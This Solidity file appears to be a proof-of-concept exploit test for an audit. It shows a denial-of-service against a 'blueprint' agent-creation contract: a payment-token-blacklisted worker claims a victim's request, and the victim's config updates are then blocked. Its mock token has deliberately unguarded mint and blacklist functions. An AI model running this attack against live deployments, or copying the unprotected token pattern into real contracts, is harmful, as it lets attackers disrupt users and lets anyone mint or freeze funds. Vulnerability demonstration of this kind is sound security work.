// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract BlacklistToken_9120_L08_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(address => bool) public blacklisted;
    uint256 public totalSupply;

    function mint(address to, uint256 a) external { balanceOf[to] += a; totalSupply += a; }
    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a; return true;
    }
    function transferFrom(address f, address t, uint256 a) external returns (bool) {
        require(!blacklisted[f], "sender blacklisted");
        require(!blacklisted[t], "recipient blacklisted");
        require(balanceOf[f] >= a, "balance");
        require(allowance[f][msg.sender] >= a, "allowance");
        balanceOf[f] -= a; balanceOf[t] += a; allowance[f][msg.sender] -= a; return true;
    }
    function setBlacklisted(address u, bool b) external { blacklisted[u] = b; }
}

contract Exploit_9120_L08_r1 is ExhibitHarness {
    BlacklistToken_9120_L08_r1 bToken;
    address victim = makeAddr("victim");
    address goodWorker = makeAddr("goodWorker");
    address attacker;

    function _setup() internal {
        bToken = new BlacklistToken_9120_L08_r1();
        bToken.mint(victim, 10_000e18);
        bToken.mint(address(this), 10_000e18);
        blueprint.addPaymentAddress(address(bToken));
        blueprint.setCreateAgentTokenCost(address(bToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(bToken), 100e18);
        vm.prank(victim);
        bToken.approve(address(blueprint), type(uint256).max);
        _measureToken(address(bToken));
        _impact("token_decimals", 18);
    }

    function _makeRequest(bytes32 pid) internal returns (bytes32 rid) {
        vm.prank(victim);
        rid = blueprint.createAgentWithToken(pid, "prop", dummyAddress, "https://app.crestal.network", address(bToken));
    }

    function exploit() internal override {
        _setup();
        attacker = makeAddr("attackerWorker");
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pidA = keccak256("projA");
        bytes32 pidB = keccak256("projB");
        bytes32 ridA = _makeRequest(pidA);
        bytes32 ridB = _makeRequest(pidB);

        // probe before: normal worker picks request A, victim updates config successfully
        vm.prank(goodWorker);
        blueprint.submitDeploymentRequest(pidA, ridA);
        (bool okB,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector, address(bToken), pidA, ridA, "cfg1"
            )
        );
        vm.prank(victim);
        (okB,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector, address(bToken), pidA, ridA, "cfg1"
            )
        );
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(bToken), pidA, ridA, "cfg1"
        ));
        // run probe as victim
        vm.prank(victim);
        (bool okBefore,) = address(blueprint).call(abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(bToken), pidA, ridA, "cfg1"
        ));
        assertTrue(okBefore, "probe before failed");

        // attacker registers as worker and is blacklisted on the payment token
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey("pk");
        vm.stopPrank();
        bToken.setBlacklisted(attacker, true);

        // attacker picks up the open request B
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, ridB);

        // probe after: victim tries to update config on request B (fresh op of same kind)
        vm.prank(victim);
        (bool okAfter,) = address(blueprint).call(abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(bToken), pidB, ridB, "cfg2"
        ));
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(bToken), pidB, ridB, "cfg2"
        ));
        assertFalse(okAfter, "update was NOT blocked - vulnerability not demonstrated");
    }
}
